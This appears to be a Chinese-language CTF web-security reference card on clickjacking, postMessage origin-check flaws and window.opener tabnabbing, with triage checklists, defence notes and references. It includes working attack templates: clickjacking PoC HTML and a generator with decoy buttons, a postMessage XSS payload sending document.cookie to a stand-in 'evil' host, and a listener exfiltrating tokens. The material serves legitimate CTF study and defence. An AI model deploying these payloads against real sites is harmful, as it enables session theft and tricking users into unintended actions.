---
title: CTF Web - 点击劫持与 postMessage：帧策略、origin 校验与 opener 链
categories: ["web"]
topics:
  - X-Frame-Options / CSP frame-ancestors
  - UI redress
  - postMessage origin 校验
  - event.source 与 targetOrigin
  - window.opener 劫持
  - handler 原型污染
signals:
  - "X-Frame-Options"
  - "frame-ancestors"
  - "addEventListener(\"message\""
  - "postMessage("
  - "window.opener"
  - "target=\"_blank\""
  - "sandbox="
load_when: 题目出现 iframe 嵌套、admin bot 访问 URL、postMessage 处理函数或 window.opener 交互，需要构造 UI redress 或消息注入时加载。
---
# 点击劫持与 postMessage：帧策略、origin 校验与 opener 链

> **适用版本**: RFC 7034（XFO）；CSP Level 3（frame-ancestors）；HTML Living Standard（web messaging / window.open）；Chrome 120+、Firefox 121+、Safari 17+
> **最后更新**: 2026-12-03
> **覆盖**: 帧嵌套策略优先级、UI redress 与双击/拖拽变体、postMessage 收发端缺陷、opener 与 COOP、原型污染、admin bot 型 CTF
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 敏感操作（删号/转账/改密/发帖）是 GET 或单次 POST，页面无二次确认。
- 响应头缺 `X-Frame-Options` 与 CSP `frame-ancestors`；或只有 `X-Frame-Options`（易被忽略/降级）。
- 前端存在 `window.addEventListener("message", handler)`，handler 里看不到 `event.origin` 比较，或用 `indexOf`/`includes`/`startsWith` 松散匹配。
- 存在 `postMessage(data, "*")`，或 `window.open` 后立刻向新窗口发消息。
- 页面有 `target="_blank"` 且无 `rel="noopener"`；或代码读 `window.opener`。
- 题目给出「report URL to admin bot」入口，flag 在管理员 Cookie 或管理员可见页面。

### 5 分钟检查清单

```bash
curl -sI https://t.example/action | grep -iE 'x-frame-options|content-security-policy'      # 帧策略
curl -sIL https://t.example/action | grep -iE '^(HTTP/|location:|x-frame|x-content)'        # 302 后是否丢头
curl -s https://t.example/ | grep -nE 'addEventListener\("message"|onmessage|postMessage\(|window\.opener'  # handler
curl -s https://t.example/static/app.js | grep -nE '\.origin|\.source|innerHTML|eval\(|insertAdjacent'
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 只有 `X-Frame-Options: SAMEORIGIN` 而无 CSP | 同源页面或子域 iframe 可承载 → 找同源 XSS/包装页 |
| CSP 里 `frame-ancestors 'self' https://a.example` | 只能在 a.example 下嵌入 → 查 a 的开放重定向或用户可控页面 |
| handler 里 `e.origin.indexOf('trusted') !== -1` 通过 | 用 `https://trusted.evil.com` 即命中 |
| handler 用 `e.data` 拼 `innerHTML` | 直接 XSS，无需点击劫持 |
| `postMessage(..., '*')` 发敏感数据 | 任意 iframe（含攻击者）可接收 → 直接外带 |
| `window.opener.location = ...` 出现 | 反向 tabnabbing：控制 opener 导航 |

## 核心知识点

### 1. 帧策略的优先级与语义

| 指令 | 取值 | 说明 |
| --- | --- | --- |
| `X-Frame-Options` | `DENY` / `SAMEORIGIN` | `ALLOW-FROM` 已废弃仅老 IE 生效；不支持多值 |
| CSP `frame-ancestors` | `'none'` / `'self'` / 源列表 / `*` | 支持通配与多源，**取代** XFO（两者同时存在时以 CSP 为准） |

关键事实：`frame-ancestors` **不能**通过 `<meta http-equiv>` 交付（只能在 HTTP 头），XFO 也不认 meta；响应头只对最终响应生效，302 链中间的头不会继承——「列表页有 XFO、详情页 302 到无头页面」是常见缺口。

### 2. UI redress 的现代形态

- **经典覆盖**：透明 iframe 叠在诱饵按钮上，受害者点击落到 iframe 内坐标；iframe 需固定尺寸并把目标元素对齐到同一坐标。
- **双击/拖拽劫持**：需两次交互的操作（先选中再确认）用 `dblclick` 或 HTML5 拖放（`dataTransfer.setData`）完成；`sandbox` 未开 `allow-same-origin` 时 DnD 仍可用。
- **cursorjacking / 同源自嵌套**：自定义 cursor 图片偏移点击点；或用目标站自己的 iframe 包装页（`/preview?url=`）绕过 `frame-ancestors 'self'`。
- **framebuster 绕过**：对方用 `if (top !== self) top.location = self.location` 破框时，用 `sandbox="allow-scripts"`（不给 `allow-top-navigation`）让它跳不动，或用双层 iframe 让 `top` 变成中间层。

### 3. postMessage 接收端的四类缺陷

```js
addEventListener('message', (e) => {
  if (e.origin.indexOf('trusted.example') === -1) return;      // 松散匹配
  document.getElementById('out').innerHTML = JSON.parse(e.data).html; // 数据进 DOM
  window.parent.postMessage({token: localStorage.token}, '*');  // 宽泛发送
});
```

| 缺陷 | 后果 |
| --- | --- |
| 不校验或松散校验 `e.origin` | 任意站点可发消息；`https://trusted.example.evil.com`、`https://evil.com/?trusted.example` 都能命中 `indexOf` |
| 校验用 `startsWith('https://trusted.example')` | 同上，前缀不锚定域边界 |
| 校验 `e.source` 缺失 | 任意窗口（含 `window.open` 的中间页）都能通过 |
| `e.data` 直接进 `innerHTML`/`eval`/`location` | 直接 XSS，`javascript:` URL 亦可 |

正确写法：`if (e.origin !== 'https://trusted.example') return;`，并核对 `e.source === expectedWindow`；发送端显式写目标源而非 `*`。

### 4. `Origin: null` 与 sandbox 的组合

`sandbox` iframe（无 `allow-same-origin`）与 `data:`/`blob:`/`file:` 文档的 `origin` 序列化为字符串 `"null"`。若 handler 写成 `if (e.origin === 'null') return;`（想拦本地文件）或干脆放行 `null`，攻击者用 `<iframe sandbox="allow-scripts" srcdoc="...">` 即可伪造该 origin。判定：**`"null"` 不是可信来源**。

### 5. opener、COOP 与 tabnabbing

| 场景 | 机制 | 利用 |
| --- | --- | --- |
| `target="_blank"` 无 `rel="noopener"` | 新页可读写 `window.opener` | 新页把 opener 导航到钓鱼页（reverse tabnabbing） |
| `window.open(url)` 后再 `postMessage` | 同源窗口间可互操作 | 若 url 被重定向到攻击者域，消息可能落到错误窗口 |
| `Cross-Origin-Opener-Policy: same-origin` | 切断 opener 引用 | 攻击链需换成 `window.name` 或服务端跳转 |
| `window.name` | 跨域可写、跨导航保留 | 作为跨域信道外带数据（不依赖 postMessage） |

### 6. CTF 中的典型题型判定

| 题型 | 入口 | 关键动作 |
| --- | --- | --- |
| admin bot 点击劫持 | 提交 URL 给 bot | 构造透明 iframe + 诱饵，让 bot 在目标域内完成操作 |
| postMessage XSS | 页面有 handler | 从攻击者页 `postMessage` 恶意 HTML 到目标 iframe |
| postMessage 数据外带 | 页面 `postMessage(token,'*')` | 打开目标页，监听 `message` 收 token |
| opener 劫持 | 目标用 `window.open(userUrl)` | 让被打开页反向导航 opener 到自建页读数据 |
| 双击/拖拽 | 需要两步确认 | 用 `dblclick` 或 `dragstart/drop` 序列 |

## 攻击链与解题流程

### Step 1：确认可被嵌套

```html
<iframe src="https://t.example/action" width="800" height="600"></iframe>
```

浏览器控制台若报 `Refused to display 'https://t.example/action' in a frame because it set 'X-Frame-Options' to 'sameorigin'` 或 CSP 违规，说明被拦。失败分支：仅同源可嵌时，去找同源可控页面（开放重定向、用户资料页、上传的 HTML/SVG），用它做中间层。

### Step 2：对齐坐标做 UI redress

```html
<style>
  iframe { position:absolute; top:0; left:0; width:1000px; height:800px; opacity:0.0001; z-index:2; border:0 }
  .decoy { position:absolute; top:320px; left:430px; z-index:1; padding:12px 28px }
</style>
<iframe src="https://t.example/admin/delete?id=1"></iframe>
<button class="decoy">领取奖励</button>
```

前提：目标操作**无 CSRF token 校验**，或 token 由服务端渲染进同源页面（iframe 内请求自带 Cookie）——这正是点击劫持区别于 CSRF 的地方：点击发生在真实页面内。失败分支：有二次确认页则改为多步点击，逐帧对齐。

### Step 3：找 postMessage handler 并注入

```js
const w = window.open('https://t.example/app');
setTimeout(() => w.postMessage(JSON.stringify({type: 'render', html: '<img src=x onerror=fetch("//evil/?"+document.cookie)>'}), '*'), 1200);
```

要点：`targetOrigin` 用 `*` 才能在跨域下送达；若目标写死源，需保证打开的就是该源。失败分支：handler 校验严格时转 Step 4 的 origin 混淆或 Step 5 的 opener 链。

### Step 4：origin 混淆的三种命中方式

| 弱校验写法 | 可用攻击源 |
| --- | --- |
| `e.origin.indexOf('trusted.example') !== -1` | `https://trusted.example.evil.com`（路径/子域都行） |
| `e.origin.startsWith('https://trusted.example')` | `https://trusted.example.evil.com` |
| `new URL(e.origin).host.endsWith('trusted.example')` | `https://nottrusted.example`（无点边界判断） |
| 校验 `document.referrer` | 用 `rel="noreferrer"` 控制或让其为空 |

若目标校验的是 `e.origin === location.origin`（只允许同源），则必须先在目标域拿到 XSS 或可上传 HTML；此时点击劫持不适用，改走存储型 XSS。

### Step 5：opener 链与数据外带

```html
<script>
  // 攻击者页：诱导目标打开新窗口；若目标把用户可控 URL 传给 window.open，
  // 被打开页即可反向操作：window.opener.location = 'https://evil.example/phish'
  const w = window.open('https://t.example/login', 'x');
</script>
```

反向外带：让目标页 `postMessage(token, '*')`，攻击者页 `addEventListener('message', e => fetch('//evil/?'+encodeURIComponent(JSON.stringify(e.data))))`。失败分支：目标设了 `COOP: same-origin`，`opener` 为 `null`，需改走 `window.name` 或服务端重定向。

### Step 6：交给 bot 并验证

把 PoC 托管到可访问地址后提交给 bot，验证三件事：bot 是否真的访问（看自己服务器日志）、iframe 是否被拦（用同环境浏览器自测，bot 侧不可观测）、操作是否生效（回查目标状态）。若 bot 只允许 `http://`，注意混合内容与 `SameSite=None` Cookie。

## 常见变体与绕过

- **只有 XFO 没有 CSP**：`SAMEORIGIN` 下用同源子域（若 Cookie 域为 `.example.com`）承载。
- **`frame-ancestors` 通配过宽**：`https://*.example.com` 允许任意子域，找子域 XSS 或用户可控子域。
- **重定向丢头 / 错误 `Content-Type`**：302 落地页无帧头；`text/plain` 上传的 HTML 在 `nosniff` 缺失时被渲染。
- **`sandbox` 缺 `allow-same-origin`**：origin 变 `null`，若目标放行 `null` 即绕过；双层 iframe 可绕 framebuster。
- **`e.data` 是字符串还是对象**：结构化克隆下对象可能带 `__proto__`，进入 `Object.assign(target, e.data)` 即原型污染，再影响后续 `innerHTML` 取值链；`JSON.parse` reviver 同理。
- **`postMessage` + `window.name`**：COOP 切断 opener 后仍可用 `window.name` 传递载荷。
- **拖拽劫持**：`dragstart` 设置 `dataTransfer`，让受害者在目标页释放，等价于一次点击。

## 工具与脚本模板

### 帧头批量探测

```bash
for u in $(cat urls.txt); do
  printf '%-50s ' "$u"; curl -sI "$u" | grep -iE 'x-frame-options|frame-ancestors' | tr '\n' ' '; echo
done
```

### 静态扫描 message handler

```bash
grep -rnE 'addEventListener\(["'"'"']message|\.origin\s*(===|indexOf|startsWith|includes)|postMessage\([^)]*,\s*['\"]\*' ./src
```

### 通用点击劫持 PoC 生成器

```python
#!/usr/bin/env python3
"""python3 gen.py https://t.example/action 430 320 > poc.html"""
import sys; url, left, top = sys.argv[1], sys.argv[2], sys.argv[3]
print(f'''<!doctype html><meta charset="utf-8"><style>
 iframe{{position:absolute;top:0;left:0;width:1200px;height:900px;opacity:0.0001;z-index:2;border:0}}
 .decoy{{position:absolute;top:{top}px;left:{left}px;z-index:1;padding:14px 30px;font:16px sans-serif}}
</style><iframe src="{url}"></iframe><button class="decoy">点击领取</button>''')
```

### 控制台调试片段

```js
addEventListener('message', e => console.log('FROM', e.origin, e.source === window.parent, e.data));
```

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 看到 XFO 就判定不可劫持 | 抓完整响应头确认无 CSP `frame-ancestors`，再用本地 iframe 实测报错文案 |
| 认为 CSP 一定能拦住 | `frame-ancestors 'self'` 下找同源可嵌页；`report-only` 模式不拦截 |
| 假设 bot 会执行 JS | 给自己的服务器看请求日志，确认 bot UA 与是否加载子资源 |
| 忽略 Cookie 属性 | `SameSite=Lax` 下跨站 iframe 内的 POST 不带 Cookie，操作会失败 |
| `postMessage` 直接发对象 | 跨域需结构化克隆，函数/循环引用会抛错；先 `JSON.stringify` |
| 以为 `'null'` origin 可信 / 忽略双击路径 | 用 `sandbox`/`data:` 自测 origin；两步操作改 `dblclick` 或 `dragstart/drop` |

## 进阶方向

- XS-Leak：用 iframe `onload` 计时、`window.length` 帧计数、缓存探测推断跨站状态（CSP `frame-ancestors` 会改变可观测性）。
- COOP/COEP 与站点隔离：`same-origin` 下 opener 泄露被切断，需转向 `window.name` 或 `document.referrer`。
- Drag-and-drop 与剪贴板劫持：`DataTransfer` 内容可控时的隐蔽点击；CSP 报告端点（`report-uri`）作为探测面。
- 旧框架的 `eval`-in-message 模式（`easyXDM`、postmessage polyfill）常自带 origin 绕过。

## 参考来源

- [RFC 7034: HTTP Header Field X-Frame-Options](https://www.rfc-editor.org/rfc/rfc7034) — 访问于 2026-12-03
- [W3C: Content Security Policy Level 3](https://www.w3.org/TR/CSP3/) — 访问于 2026-12-03
- [MDN: Window.postMessage()](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) — 访问于 2026-12-03
- [HTML Standard: Web messaging](https://html.spec.whatwg.org/multipage/web-messaging.html) — 访问于 2026-12-03
- [PortSwigger: Clickjacking](https://portswigger.net/web-security/clickjacking) — 访问于 2026-12-03
- [PortSwigger: Controlling the web message source](https://portswigger.net/web-security/dom-based/controlling-the-web-message-source) — 访问于 2026-12-03
- [OWASP Cheat Sheet: Clickjacking Defense](https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html) — 访问于 2026-12-03
- [MDN: Cross-Origin-Opener-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cross-Origin-Opener-Policy) — 访问于 2026-12-03
